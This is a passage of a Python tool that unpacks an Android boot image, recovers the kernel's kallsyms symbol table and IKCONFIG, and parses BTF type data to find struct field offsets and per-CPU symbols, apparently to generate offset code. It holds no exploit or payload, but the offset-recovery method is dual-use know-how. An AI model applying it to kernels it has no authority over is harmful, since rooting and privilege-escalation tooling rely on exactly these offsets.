#!/usr/bin/env python3

from __future__ import annotations

import argparse
import gzip
import hashlib
import json
import os
import re
import shutil
import stat
import struct
import subprocess
import sys
import tempfile
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any


class GenerationError(RuntimeError):
    pass

def fail(message: str) -> "NoReturn":  # type: ignore[name-defined]
    raise GenerationError(message)


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def u16(data: bytes, off: int) -> int:
    if off < 0 or off + 2 > len(data):
        fail(f"读取 u16 越界: 0x{off:x}")
    return struct.unpack_from("<H", data, off)[0]


def u32(data: bytes, off: int) -> int:
    if off < 0 or off + 4 > len(data):
        fail(f"读取 u32 越界: 0x{off:x}")
    return struct.unpack_from("<I", data, off)[0]


def u64(data: bytes, off: int) -> int:
    if off < 0 or off + 8 > len(data):
        fail(f"读取 u64 越界: 0x{off:x}")
    return struct.unpack_from("<Q", data, off)[0]


def align_up(value: int, alignment: int) -> int:
    if alignment <= 0 or alignment & (alignment - 1):
        fail(f"非法对齐值: {alignment}")
    return (value + alignment - 1) & -alignment


def parse_int(value: Any, name: str) -> int:
    if isinstance(value, bool):
        fail(f"{name} 不接受布尔值")
    if isinstance(value, int):
        result = value
    elif isinstance(value, str):
        try:
            result = int(value, 0)
        except ValueError as exc:
            raise GenerationError(f"{name} 不是合法整数: {value!r}") from exc
    else:
        fail(f"{name} 必须是整数或 0x... 字符串")
    if result < 0 or result >= 1 << 64:
        fail(f"{name} 超出 uint64 范围: {result}")
    return result


def is_power_of_two(value: int) -> bool:
    return value > 0 and value & (value - 1) == 0


def is_canonical_kernel_pointer(value: int) -> bool:
    return (value >> 48) == 0xFFFF and value >= 0xFFFF000000000000


def c_string_literal(value: str) -> str:
    if "\x00" in value or "\n" in value or "\r" in value:
        fail("C 字符串含 NUL/换行")
    return json.dumps(value, ensure_ascii=False)


def read_cstr(data: bytes, off: int, max_len: int = 4096) -> str:
    if off < 0 or off >= len(data):
        fail(f"C 字符串地址越界: 0x{off:x}")
    end = data.find(b"\x00", off, min(len(data), off + max_len))
    if end < 0:
        fail(f"C 字符串在 {max_len} 字节内未终止: 0x{off:x}")
    try:
        return data[off:end].decode("utf-8")
    except UnicodeDecodeError as exc:
        raise GenerationError(f"C 字符串不是 UTF-8: 0x{off:x}") from exc


@dataclass
class BootInfo:
    kernel_size: int
    kernel: bytes
    kernel_sha256: str
    image_size: int


def extract_boot_kernel(path: Path) -> BootInfo:
    flags = os.O_RDONLY
    if hasattr(os, "O_CLOEXEC"):
        flags |= os.O_CLOEXEC
    if hasattr(os, "O_NOFOLLOW"):
        flags |= os.O_NOFOLLOW
    if hasattr(os, "O_NONBLOCK"):
        flags |= os.O_NONBLOCK
    try:
        fd = os.open(path, flags)
    except OSError as exc:
        raise GenerationError(f"无法打开 boot.img 普通文件快照: {path}: {exc}") from exc
    try:
        before = os.fstat(fd)
        if not stat.S_ISREG(before.st_mode):
            fail("--boot 必须是普通文件，拒绝符号链接/设备文件")
        chunks: list[bytes] = []
        while True:
            chunk = os.read(fd, 1024 * 1024)
            if not chunk:
                break
            chunks.append(chunk)
        after = os.fstat(fd)
        stable_fields = ("st_dev", "st_ino", "st_size", "st_mtime_ns", "st_ctime_ns")
        if any(getattr(before, key) != getattr(after, key) for key in stable_fields):
            fail("读取期间 boot.img 元数据发生变化，拒绝混合快照")
        boot = b"".join(chunks)
        if len(boot) != before.st_size:
            fail("boot.img 快照长度与 fstat 不一致")
    finally:
        os.close(fd)
    if len(boot) < 4096:
        fail("boot.img 小于一个 4K 页")
    if boot[:8] != b"ANDROID!":
        fail("输入不是 Android boot image（缺少 ANDROID! magic）")
    kernel_size = u32(boot, 8)
    header_size = u32(boot, 20)
    header_version = u32(boot, 40)
    expected_header_sizes = {3: 0x62C, 4: 0x630}
    if header_version not in expected_header_sizes:
        fail(f"只支持 Android boot header v3/v4，实际 v{header_version}")
    if header_size != expected_header_sizes[header_version]:
        fail(
            f"boot header_size 与 v{header_version} 不符: "
            f"0x{header_size:x} != 0x{expected_header_sizes[header_version]:x}"
        )
    kernel_offset = align_up(header_size, 4096)
    if kernel_size < 0x10000:
        fail(f"kernel_size 异常过小: 0x{kernel_size:x}")
    kernel_end = kernel_offset + kernel_size
    if kernel_end < kernel_offset or kernel_end > len(boot):
        fail("boot.img 声明的 kernel 范围越界")
    kernel = boot[kernel_offset:kernel_end]
    if len(kernel) < 64:
        fail("kernel payload 太短")
    if kernel[0x38:0x3C] != b"ARM\x64":
        fail("kernel 缺少 arm64 Image magic ARM\\x64@0x38")
    text_offset = u64(kernel, 8)
    image_size = u64(kernel, 16)
    image_flags = u64(kernel, 24)
    pe_offset = u32(kernel, 60)
    if image_size < kernel_size or image_size > 1 << 32:
        fail(
            f"arm64 Image image_size 不覆盖 payload 或异常: "
            f"image_size=0x{image_size:x}, kernel_size=0x{kernel_size:x}"
        )
    if pe_offset >= len(kernel) or pe_offset & 3:
        fail(f"PE offset 非法: 0x{pe_offset:x}")
    if kernel[pe_offset:pe_offset + 4] != b"PE\x00\x00":
        fail("arm64 Image 的 PE/COFF stub magic 不匹配")
    return BootInfo(
        kernel_size=kernel_size,
        kernel=kernel,
        kernel_sha256=sha256_bytes(kernel),
        image_size=image_size,
    )


def extract_ikconfig(kernel: bytes) -> tuple[str, dict[str, str], dict[str, Any]]:
    start_magic = b"IKCFG_ST"
    end_magic = b"IKCFG_ED"
    starts = [m.start() for m in re.finditer(re.escape(start_magic), kernel)]
    ends = [m.start() for m in re.finditer(re.escape(end_magic), kernel)]
    if len(starts) != 1 or len(ends) != 1 or ends[0] <= starts[0] + len(start_magic):
        fail(f"IKCONFIG 标记不唯一或顺序错误: starts={starts}, ends={ends}")
    compressed = kernel[starts[0] + len(start_magic):ends[0]]
    try:
        raw = gzip.decompress(compressed)
        text = raw.decode("utf-8")
    except (OSError, UnicodeDecodeError) as exc:
        raise GenerationError(f"IKCONFIG gzip/UTF-8 解码失败: {exc}") from exc
    config: dict[str, str] = {}
    for line in text.splitlines():
        if line.startswith("CONFIG_") and "=" in line:
            key, value = line.split("=", 1)
            if key in config and config[key] != value:
                fail(f"IKCONFIG 重复冲突项: {key}")
            config[key] = value
    required = {
        "CONFIG_ARM64_VA_BITS",
        "CONFIG_ARM64_PA_BITS",
        "CONFIG_ARM64_4K_PAGES",
        "CONFIG_PGTABLE_LEVELS",
        "CONFIG_NR_CPUS",
    }
    missing = sorted(required - config.keys())
    if missing:
        fail(f"IKCONFIG 缺少必要项: {missing}")
    meta = {
        "起始偏移": f"0x{starts[0]:x}",
        "结束偏移": f"0x{ends[0]:x}",
        "解压后字节数": len(raw),
    }
    return text, config, meta


@dataclass
class KallsymsInfo:
    num_syms: int
    names_off: int
    markers_off: int
    token_table_off: int
    token_index_off: int
    address_table_off: int
    relative_base_off: int
    relative_base: int
    symbols: list[tuple[int, str, str, int]]
    names_end: int
    marker_count: int
    address_schema: str

    def offsets_for(self, name: str) -> list[int]:
        return sorted({off for _, _, n, off in self.symbols if n == name})

    def one(self, name: str) -> int:
        values = self.offsets_for(name)
        if len(values) != 1:
            fail(f"kallsyms 符号 {name!r} 候选不唯一: {[hex(x) for x in values]}")
        return values[0]

    def containing(self, fragments: Iterable[str], description: str) -> int:
        fragments = tuple(fragments)
        values = sorted(
            {
                off
                for _, _, name, off in self.symbols
                if all(fragment in name for fragment in fragments)
            }
        )
        if len(values) != 1:
            fail(
                f"kallsyms {description} 候选不唯一: fragments={fragments}, "
                f"offsets={[hex(x) for x in values]}"
            )
        return values[0]


def _valid_token_table_start(
    data: bytes, token_index_off: int, offsets: tuple[int, ...]
) -> list[int]:
    last = offsets[-1]
    results: list[int] = []
    for total in range(last + 1, last + 160):
        start = token_index_off - total
        if start < 0:
            continue
        ok = True
        for i in range(255):
            a = start + offsets[i]
            b = start + offsets[i + 1]
            if b <= a or b > token_index_off or data[b - 1] != 0:
                ok = False
                break
            token = data[a:b - 1]
            if not token or any(ch < 0x20 or ch > 0x7E for ch in token):
                ok = False
                break
        if not ok:
            continue
        last_start = start + last
        nul = data.find(b"\x00", last_start, token_index_off)
        if nul < 0:
            continue
        token = data[last_start:nul]
        if not token or any(ch < 0x20 or ch > 0x7E for ch in token):
            continue
        if any(data[nul + 1:token_index_off]):
            continue
        results.append(start)
    return results


def locate_token_tables(data: bytes) -> tuple[int, int, tuple[int, ...]]:
    candidates: list[tuple[int, int, tuple[int, ...]]] = []
    pos = 0
    limit = len(data) - 512
    while pos <= limit:
        pos = data.find(b"\x00\x00", pos, limit + 2)
        if pos < 0:
            break
        if pos & 1:
            pos += 1
            continue
        second = u16(data, pos + 2)
        if not (1 <= second <= 0x100):
            pos += 2
            continue
        first16 = struct.unpack_from("<16H", data, pos)
        if not all(first16[i] < first16[i + 1] for i in range(15)):
            pos += 2
            continue
        values = struct.unpack_from("<256H", data, pos)
        if values[0] != 0 or values[-1] > 0x8000:
            pos += 2
            continue
        if not all(values[i] < values[i + 1] for i in range(255)):
            pos += 2
            continue
        starts = _valid_token_table_start(data, pos, values)
        for start in starts:
            candidates.append((start, pos, values))
        pos += 2
    unique = {(a, b): (a, b, c) for a, b, c in candidates}
    if len(unique) != 1:
        fail(
            "kallsyms token_table/token_index 候选不唯一: "
            + repr([(hex(a), hex(b)) for a, b in unique])
        )
    return next(iter(unique.values()))


def locate_markers(data: bytes, token_table_off: int) -> tuple[int, tuple[int, ...]]:
    candidates: dict[int, tuple[int, ...]] = {}
    for padding in range(0, 32, 4):
        end = token_table_off - padding
        if end < 8 or end & 3:
            continue
        if padding and any(data[end:token_table_off]):
            continue
        p = end - 4
        current = u32(data, p)
        reverse = [current]
        while p >= 4 and len(reverse) < 1_000_000:
            previous = u32(data, p - 4)
            if previous >= current:
                break
            reverse.append(previous)
            p -= 4
            current = previous
            if previous == 0:
                break
        if reverse[-1] != 0:
            continue
        values = tuple(reversed(reverse))
        if len(values) < 16 or values[-1] > token_table_off:
            continue
        start = end - 4 * len(values)
        candidates[start] = values
    if len(candidates) != 1:
        fail(
            "kallsyms markers 候选不唯一: "
            + repr([(hex(k), len(v)) for k, v in candidates.items()])
        )
    return next(iter(candidates.items()))


def compressed_symbol_end(data: bytes, pos: int, limit: int) -> int:
    if pos >= limit:
        fail("kallsyms names 长度字节越界")
    length = data[pos]
    pos += 1
    if length & 0x80:
        if pos >= limit:
            fail("kallsyms names 扩展长度字节越界")
        length = (length & 0x7F) | (data[pos] << 7)
        pos += 1
    if length <= 0 or pos + length > limit:
        fail("kallsyms names 记录长度非法")
    return pos + length


def validate_names_candidate(
    data: bytes,
    names_off: int,
    num_syms: int,
    markers_off: int,
    markers: tuple[int, ...],
) -> tuple[bool, int]:
    expected_count = (num_syms + 255) // 256
    if expected_count != len(markers):
        return False, names_off
    pos = names_off
    try:
        for index in range(num_syms):
            if index % 256 == 0 and pos - names_off != markers[index // 256]:
                return False, pos
            pos = compressed_symbol_end(data, pos, markers_off)
    except GenerationError:
        return False, pos
    if pos > markers_off or markers_off - pos > 7:
        return False, pos
    if any(data[pos:markers_off]):
        return False, pos
    return True, pos


def locate_names(
    data: bytes, markers_off: int, markers: tuple[int, ...]
) -> tuple[int, int, int]:
    min_num = (len(markers) - 1) * 256 + 1
    max_num = len(markers) * 256
    search_start = max(0, markers_off - min(markers_off, 16 * 1024 * 1024))
    candidates: list[tuple[int, int, int]] = []
    for num_off in range(align_up(search_start, 4), markers_off - 4, 4):
        num = u32(data, num_off)
        if not (min_num <= num <= max_num):
            continue
        for gap in range(4, 68, 4):
            names_off = num_off + gap
            if names_off >= markers_off:
                break
            if any(data[num_off + 4:names_off]):
                continue
            ok, names_end = validate_names_candidate(
                data, names_off, num, markers_off, markers
            )
            if ok:
                candidates.append((num_off, names_off, names_end))
    unique = list(dict.fromkeys(candidates))
    if len(unique) != 1:
        fail(
            "kallsyms num_syms/names 候选不唯一: "
            + repr([(hex(a), hex(b), hex(c)) for a, b, c in unique])
        )
    num_off, names_off, names_end = unique[0]
    return u32(data, num_off), names_off, names_end


def decode_kallsyms_names(
    data: bytes,
    names_off: int,
    num_syms: int,
    token_table_off: int,
    token_index: tuple[int, ...],
    names_limit: int,
) -> list[tuple[str, str]]:
    tokens: list[str] = []
    for rel in token_index:
        token = read_cstr(data, token_table_off + rel, 256)
        if not token or any(ord(ch) < 0x20 or ord(ch) > 0x7E for ch in token):
            fail("kallsyms token 含空串或非 ASCII 字符")
        tokens.append(token)
    result: list[tuple[str, str]] = []
    pos = names_off
    for _ in range(num_syms):
        length = data[pos]
        pos += 1
        if length & 0x80:
            length = (length & 0x7F) | (data[pos] << 7)
            pos += 1
        encoded = data[pos:pos + length]
        pos += length
        expanded = "".join(tokens[index] for index in encoded)
        if len(expanded) < 2:
            fail("kallsyms 展开出空符号")
        result.append((expanded[0], expanded[1:]))
    if pos > names_limit:
        fail("kallsyms names 完整解码越界")
    return result


def locate_u32_offset_table(
    data: bytes,
    names: list[tuple[str, str]],
    token_index_off: int,
    image_size: int,
) -> tuple[int, tuple[int, ...]]:
    # 当前生成路线支持 CONFIG_KALLSYMS_BASE_RELATIVE 的 u32 RVA 表。
    # 不假定紧邻 token_index；搜索首三个自描述符号地址模式并全表验证。
    if len(names) < 3 or [name for _, name in names[:3]] != [
        "_text",
        "__pi__text",
        "_stext",
    ]:
        fail(f"kallsyms 首三符号不符合当前固定点: {names[:3]!r}")
    signature = struct.pack("<III", 0, 0, 0x10000)
    search_start = token_index_off + 512
    candidates: list[tuple[int, tuple[int, ...]]] = []
    pos = search_start
    table_bytes = len(names) * 4
    while True:
        pos = data.find(signature, pos)
        if pos < 0:
            break
        if pos & 3 or pos + table_bytes > len(data):
            pos += 1
            continue
        values = struct.unpack_from(f"<{len(names)}I", data, pos)
        if values[-1] != image_size:
            pos += 4
            continue
        if any(value > image_size for value in values):
            pos += 4
            continue
        if not all(values[i] <= values[i + 1] for i in range(len(values) - 1)):
            pos += 4
            continue
        candidates.append((pos, values))
        pos += 4
    if len(candidates) != 1:
        fail(
            "只支持且必须唯一识别 u32 base-relative kallsyms 地址表；候选="
            + repr([hex(off) for off, _ in candidates])
        )
    return candidates[0]


def recover_kallsyms(data: bytes, kernel_size: int, image_size: int) -> KallsymsInfo:
    token_table_off, token_index_off, token_index = locate_token_tables(data)
    markers_off, markers = locate_markers(data, token_table_off)
    num_syms, names_off, names_end = locate_names(data, markers_off, markers)
    decoded_names = decode_kallsyms_names(
        data, names_off, num_syms, token_table_off, token_index, markers_off
    )
    address_table_off, addresses = locate_u32_offset_table(
        data, decoded_names, token_index_off, image_size
    )
    symbols = [
        (index, typ, name, addresses[index])
        for index, (typ, name) in enumerate(decoded_names)
    ]
    info = KallsymsInfo(
        num_syms=num_syms,
        names_off=names_off,
        markers_off=markers_off,
        token_table_off=token_table_off,
        token_index_off=token_index_off,
        address_table_off=address_table_off,
        relative_base_off=0,
        relative_base=0,
        symbols=symbols,
        names_end=names_end,
        marker_count=len(markers),
        address_schema="u32-base-relative",
    )
    self_checks = {
        "kallsyms_names": names_off,
        "kallsyms_markers": markers_off,
        "kallsyms_token_table": token_table_off,
        "kallsyms_token_index": token_index_off,
        "kallsyms_offsets": address_table_off,
    }
    for name, expected in self_checks.items():
        actual = info.one(name)
        if actual != expected:
            fail(f"kallsyms 自描述校验失败: {name}=0x{actual:x}, 实际组件=0x{expected:x}")
    num_symbol = info.one("kallsyms_num_syms")
    if num_symbol >= names_off or u32(data, num_symbol) != num_syms:
        fail("kallsyms_num_syms 自描述值/位置校验失败")
    relative_base_off = info.one("kallsyms_relative_base")
    if relative_base_off + 8 > len(data):
        fail("kallsyms_relative_base 位于 payload 外")
    relative_base = u64(data, relative_base_off)
    if not is_canonical_kernel_pointer(relative_base):
        fail(f"kallsyms_relative_base 不是规范内核指针: 0x{relative_base:x}")
    if address_table_off + num_syms * 4 != relative_base_off:
        fail("kallsyms offsets 末尾未与 relative_base 自描述符号精确相接")
    if info.one("kallsyms_seqs_of_names") != relative_base_off + 8:
        fail("kallsyms_seqs_of_names 未紧随 relative_base")
    if info.one("_text") != 0 or info.one("_stext") != 0x10000:
        fail("_text/_stext 固定点校验失败")
    if info.one("_edata") != kernel_size:
        fail(
            f"_edata 与 boot kernel_size 不闭合: 0x{info.one('_edata'):x} != 0x{kernel_size:x}"
        )
    if info.one("_end") != image_size:
        fail(f"_end 与 Image image_size 不闭合: 0x{info.one('_end'):x} != 0x{image_size:x}")
    info.relative_base_off = relative_base_off
    info.relative_base = relative_base
    return info


BTF_KIND = {
    0: "UNKN",
    1: "INT",
    2: "PTR",
    3: "ARRAY",
    4: "STRUCT",
    5: "UNION",
    6: "ENUM",
    7: "FWD",
    8: "TYPEDEF",
    9: "VOLATILE",
    10: "CONST",
    11: "RESTRICT",
    12: "FUNC",
    13: "FUNC_PROTO",
    14: "VAR",
    15: "DATASEC",
    16: "FLOAT",
    17: "DECL_TAG",
    18: "TYPE_TAG",
    19: "ENUM64",
}


@dataclass(frozen=True)
class BTFMember:
    name: str
    type_id: int
    bit_offset: int
    bit_size: int


@dataclass
class BTFType:
    type_id: int
    name: str
    kind: str
    size_type: int
    vlen: int
    kflag: bool
    members: list[BTFMember] = field(default_factory=list)
    array: tuple[int, int, int] | None = None
    params: list[tuple[str, int]] = field(default_factory=list)
    enum_values: list[tuple[str, int]] = field(default_factory=list)
    datasec: list[tuple[int, int, int]] = field(default_factory=list)
    int_encoding: int | None = None
    var_linkage: int | None = None
    component_idx: int | None = None


@dataclass
class BTFInfo:
    offset: int
    end: int
    type_len: int
    str_len: int
    types: list[BTFType | None]

    def unwrap(self, type_id: int) -> int:
        if type_id == 0:
            return 0
        seen: set[int] = set()
        while 0 < type_id < len(self.types):
            if type_id in seen:
                fail("BTF qualifier/typedef 形成环")
            seen.add(type_id)
            typ = self.types[type_id]
            if typ is None:
                fail(f"BTF type id 无记录: {type_id}")
            if typ.kind not in {"TYPEDEF", "VOLATILE", "CONST", "RESTRICT", "TYPE_TAG"}:
                return type_id
            type_id = typ.size_type
        if type_id == 0:
            return 0
        fail(f"BTF type id 越界: {type_id}")

    def _equivalent(
        self,
        left_id: int,
        right_id: int,
        proven: set[tuple[int, int]],
        active: set[tuple[int, int]],
    ) -> bool:
        """Exact cycle-aware structural equivalence, independent of BTF IDs."""
        left_id = self.unwrap(left_id)
        right_id = self.unwrap(right_id)
        if left_id == right_id:
            return True
        if left_id == 0 or right_id == 0:
            return left_id == right_id
        pair = (left_id, right_id)
        if pair in proven or pair in active or (right_id, left_id) in active:
            return True
        left = self.types[left_id]
        right = self.types[right_id]
        assert left is not None and right is not None
        if (
            left.kind != right.kind
            or left.name != right.name
            or left.vlen != right.vlen
            or left.kflag != right.kflag
        ):
            return False
        active.add(pair)

        def eq(a: int, b: int) -> bool:
            return self._equivalent(a, b, proven, active)

        result: bool
        if left.kind in {"INT", "ENUM", "ENUM64", "FLOAT", "FWD"}:
            result = (
                left.size_type == right.size_type
                and left.int_encoding == right.int_encoding
                and left.enum_values == right.enum_values
            )
        elif left.kind == "PTR":
            result = eq(left.size_type, right.size_type)
        elif left.kind == "ARRAY":
            result = bool(
                left.array and right.array
                and left.array[2] == right.array[2]
                and eq(left.array[0], right.array[0])
                and eq(left.array[1], right.array[1])
            )
        elif left.kind in {"STRUCT", "UNION"}:
            result = left.size_type == right.size_type and len(left.members) == len(right.members)
            if result:
                for a, b in zip(left.members, right.members, strict=True):
                    if (
                        a.name != b.name
                        or a.bit_offset != b.bit_offset
                        or a.bit_size != b.bit_size
                        or not eq(a.type_id, b.type_id)
                    ):
                        result = False
                        break
        elif left.kind == "FUNC_PROTO":
            result = eq(left.size_type, right.size_type) and len(left.params) == len(right.params)
            if result:
                result = all(
                    a_name == b_name and eq(a_type, b_type)
                    for (a_name, a_type), (b_name, b_type)
                    in zip(left.params, right.params, strict=True)
                )
        elif left.kind in {"FUNC", "VAR", "DECL_TAG"}:
            result = (
                left.var_linkage == right.var_linkage
                and left.component_idx == right.component_idx
                and eq(left.size_type, right.size_type)
            )
        elif left.kind == "DATASEC":
            result = left.size_type == right.size_type and len(left.datasec) == len(right.datasec)
            if result:
                result = all(
                    a_off == b_off and a_size == b_size and eq(a_type, b_type)
                    for (a_type, a_off, a_size), (b_type, b_off, b_size)
                    in zip(left.datasec, right.datasec, strict=True)
                )
        else:
            # Qualifiers/typedefs/type-tags are removed by unwrap; remaining kinds
            # have a scalar size/type payload that must match exactly.
            result = left.size_type == right.size_type
        active.remove(pair)
        if result:
            proven.add(pair)
            proven.add((right_id, left_id))
        return result

    def named(self, name: str, kinds: set[str]) -> BTFType:
        matches = [
            typ
            for typ in self.types[1:]
            if typ is not None and typ.name == name and typ.kind in kinds
        ]
        if not matches:
            fail(f"BTF 未找到 {kinds} {name!r}")
        proven: set[tuple[int, int]] = set()
        if any(
            not self._equivalent(matches[0].type_id, typ.type_id, proven, set())
            for typ in matches[1:]
        ):
            fail(
                f"BTF 同名类型 {name!r} 存在不等价结构: "
                f"ids={[typ.type_id for typ in matches]}"
            )
        return matches[0]

    def struct(self, name: str) -> BTFType:
        return self.named(name, {"STRUCT", "UNION"})

    def size(self, name: str) -> int:
        return self.struct(name).size_type

    def _member_offsets(
        self,
        type_id: int,
        field_name: str,
        base_bits: int,
        seen: set[int],
    ) -> list[int]:
        type_id = self.unwrap(type_id)
        if type_id in seen:
            return []
        typ = self.types[type_id]
        assert typ is not None
        if typ.kind not in {"STRUCT", "UNION"}:
            return []
        results: list[int] = []
        for member in typ.members:
            off = base_bits + member.bit_offset
            if member.name == field_name:
                if off & 7:
                    fail(f"BTF 字段 {field_name} 不是字节对齐")
                results.append(off // 8)
            if member.name == "":
                results.extend(
                    self._member_offsets(
                        member.type_id, field_name, off, seen | {type_id}
                    )
                )
        return results

    def field(self, struct_name: str, field_name: str) -> int:
        typ = self.struct(struct_name)
        values = sorted(
            set(self._member_offsets(typ.type_id, field_name, 0, set()))
        )
        if len(values) != 1:
            fail(
                f"BTF 字段 {struct_name}.{field_name} 候选不唯一: "
                f"{[hex(v) for v in values]}"
            )
        return values[0]

    def nested_field(self, struct_name: str, path: tuple[str, ...]) -> int:
        current = self.struct(struct_name)
        total = 0
        for field_name in path:
            direct = [m for m in current.members if m.name == field_name]
            if len(direct) != 1:
                fail(f"BTF 嵌套路径 {struct_name}.{'.'.join(path)} 在 {field_name} 不唯一")
            member = direct[0]
            if member.bit_offset & 7:
                fail("BTF 嵌套字段不是字节对齐")
            total += member.bit_offset // 8
            next_id = self.unwrap(member.type_id)
            next_type = self.types[next_id]
            assert next_type is not None
            current = next_type
        return total

    def direct_member(self, struct_name: str, field_name: str) -> BTFMember:
        typ = self.struct(struct_name)
        matches = [member for member in typ.members if member.name == field_name]
        if len(matches) != 1:
            fail(f"BTF 直接字段 {struct_name}.{field_name} 候选不唯一")
        return matches[0]

    def type_size(self, type_id: int, seen: frozenset[int] = frozenset()) -> int:
        type_id = self.unwrap(type_id)
        if type_id == 0:
            return 0
        if type_id in seen:
            fail("BTF 按值类型大小形成环")
        typ = self.types[type_id]
        assert typ is not None
        if typ.kind == "PTR":
            return 8
        if typ.kind == "ARRAY" and typ.array:
            element, _, count = typ.array
            return count * self.type_size(element, seen | {type_id})
        if typ.kind in {"INT", "STRUCT", "UNION", "ENUM", "ENUM64", "FLOAT"}:
            return typ.size_type
        fail(f"BTF 类型 {typ.kind} 没有可用于字段消费验证的大小")

    def direct_field_size(self, struct_name: str, field_name: str) -> int:
        return self.type_size(self.direct_member(struct_name, field_name).type_id)

    def enum_value(self, enum_name: str, member_name: str) -> int:
        enum = self.named(enum_name, {"ENUM", "ENUM64"})
        values = [value for name, value in enum.enum_values if name == member_name]
        if len(values) != 1:
            fail(f"BTF enum {enum_name}.{member_name} 候选不唯一")
        return values[0]

    def unique_enum_member_value(self, member_name: str) -> int:
        matches = [
            (typ.type_id, value)
            for typ in self.types[1:]
            if typ is not None and typ.kind in {"ENUM", "ENUM64"}
            for name, value in typ.enum_values
            if name == member_name
        ]
        if len(matches) != 1:
            fail(f"BTF enum member {member_name} 候选不唯一: {matches}")
        return matches[0][1]

    def validate_percpu_entry_task(self, per_cpu_start: int, entry_task: int) -> dict[str, int]:
        var_types = [
            typ for typ in self.types[1:]
            if typ is not None and typ.kind == "VAR" and typ.name == "__entry_task"
        ]
        if len(var_types) != 1:
            fail(f"BTF __entry_task VAR 候选数异常: {len(var_types)}")
        var_id = var_types[0].type_id
        datasecs = [
            typ for typ in self.types[1:]
            if typ is not None and typ.kind == "DATASEC" and typ.name == ".data..percpu"
        ]
        if len(datasecs) != 1:
            fail(f"BTF .data..percpu DATASEC 候选数异常: {len(datasecs)}")
        entries = [(off, size) for tid, off, size in datasecs[0].datasec if tid == var_id]
        if len(entries) != 1:
            fail("BTF .data..percpu 未唯一包含 __entry_task")
        off, size = entries[0]
        if per_cpu_start + off != entry_task or size != 8:
            fail("BTF __entry_task DATASEC offset/size 与 kallsyms 不闭合")
        return {"datasec_offset": off, "size": size}


def _btf_cstr(strings: bytes, off: int) -> str:
    if off == 0:
        return ""
    if off < 0 or off >= len(strings):
        fail(f"BTF 字符串 offset 越界: {off}")
    end = strings.find(b"\x00", off)
    if end < 0:
        fail("BTF 字符串未终止")
    try:
        return strings[off:end].decode("utf-8")
    except UnicodeDecodeError as exc:
        raise GenerationError("BTF 字符串不是 UTF-8") from exc


def parse_btf_at(data: bytes, off: int) -> BTFInfo:
    if off + 24 > len(data):
        fail("BTF header 越界")
    magic, version, flags, hdr_len, type_off, type_len, str_off, str_len = struct.unpack_from(
        "<HBBIIIII", data, off
    )
    if magic != 0xEB9F or version != 1 or flags != 0 or hdr_len < 24:
        fail("BTF header 字段不支持")
    type_start = off + hdr_len + type_off
    type_end = type_start + type_len
    str_start = off + hdr_len + str_off
    str_end = str_start + str_len
    if not (off <= type_start <= type_end <= len(data)):
        fail("BTF type 区越界")
    if not (off <= str_start <= str_end <= len(data)):
        fail("BTF string 区越界")
    if type_off & 3 or type_start & 3 or type_end > str_start:
        fail("BTF type/string section 未对齐或重叠")
    strings = data[str_start:str_end]
    if not strings or strings[0] != 0:
        fail("BTF string section 首字节不是 NUL")
    types: list[BTFType | None] = [None]
    p = type_start
    while p < type_end:
        if p + 12 > type_end:
            fail("BTF type header 截断")
        type_id = len(types)
        name_off, info, size_type = struct.unpack_from("<III", data, p)
        p += 12
        vlen = info & 0xFFFF
        kind_id = (info >> 24) & 0x1F
        kflag = bool(info & 0x80000000)
        kind = BTF_KIND.get(kind_id)
        if kind is None or kind == "UNKN":
            fail(f"不支持/非法 BTF kind={kind_id}, type_id={type_id}")
        typ = BTFType(
            type_id=type_id,
            name=_btf_cstr(strings, name_off),
            kind=kind,
            size_type=size_type,
            vlen=vlen,
            kflag=kflag,
        )
        if kind in {"STRUCT", "UNION"}:
            need = 12 * vlen
            if p + need > type_end:
                fail("BTF struct/union members 截断")
            for _ in range(vlen):
                member_name_off, member_type, raw = struct.unpack_from("<III", data, p)
                p += 12
                bit_size = raw >> 24 if kflag else 0
                bit_offset = raw & 0xFFFFFF if kflag else raw
                typ.members.append(
                    BTFMember(
                        _btf_cstr(strings, member_name_off),
                        member_type,
                        bit_offset,
                        bit_size,
                    )
                )
        elif kind == "ARRAY":
            if p + 12 > type_end:
                fail("BTF array 截断")
            typ.array = struct.unpack_from("<III", data, p)
            p += 12
        elif kind == "INT":
            if p + 4 > type_end:
                fail("BTF INT 载荷截断")
            typ.int_encoding = u32(data, p)
            p += 4
        elif kind == "ENUM":
            need = 8 * vlen
            if p + need > type_end:
                fail("BTF ENUM 载荷截断")
            for _ in range(vlen):
                enum_name_off, raw_value = struct.unpack_from("<II", data, p)
                p += 8
                value = struct.unpack("<i", struct.pack("<I", raw_value))[0] if kflag else raw_value
                typ.enum_values.append((_btf_cstr(strings, enum_name_off), value))
        elif kind == "FUNC_PROTO":
            need = 8 * vlen
            if p + need > type_end:
                fail("BTF FUNC_PROTO 参数截断")
            for _ in range(vlen):
                param_name_off, param_type = struct.unpack_from("<II", data, p)
                p += 8
                typ.params.append((_btf_cstr(strings, param_name_off), param_type))
        elif kind == "VAR":
            if p + 4 > type_end:
                fail("BTF VAR 载荷截断")
            typ.var_linkage = u32(data, p)
            p += 4
        elif kind == "DATASEC":
            need = 12 * vlen
            if p + need > type_end:
                fail("BTF DATASEC 截断")
            for _ in range(vlen):
                typ.datasec.append(struct.unpack_from("<III", data, p))
                p += 12
        elif kind == "DECL_TAG":
            if p + 4 > type_end:
                fail("BTF DECL_TAG 载荷截断")
            typ.component_idx = struct.unpack_from("<i", data, p)[0]
            p += 4
        elif kind == "ENUM64":
            need = 12 * vlen
            if p + need > type_end:
                fail("BTF ENUM64 载荷截断")
            for _ in range(vlen):
                enum_name_off, low, high = struct.unpack_from("<III", data, p)
                p += 12
                value = low | (high << 32)
                if kflag and high & 0x80000000:
                    value -= 1 << 64
                typ.enum_values.append((_btf_cstr(strings, enum_name_off), value))
        elif kind in {
            "PTR", "FWD", "TYPEDEF", "VOLATILE", "CONST", "RESTRICT",
            "FUNC", "FLOAT", "TYPE_TAG",
        }:
            pass
        if p > type_end:
            fail(f"BTF type_id={type_id} 载荷越界")
        types.append(typ)
    if p != type_end:
        fail("BTF type 区未精确消费")
    max_id = len(types) - 1

    def check_ref(type_id: int, where: str, allow_zero: bool) -> None:
        if type_id == 0 and allow_zero:
            return
        if not (1 <= type_id <= max_id):
            fail(f"BTF {where} 引用越界 type_id={type_id}")

    for typ in types[1:]:
        assert typ is not None
        where = f"type_id={typ.type_id}/{typ.kind}"
        if typ.kind == "PTR":
            check_ref(typ.size_type, where, True)
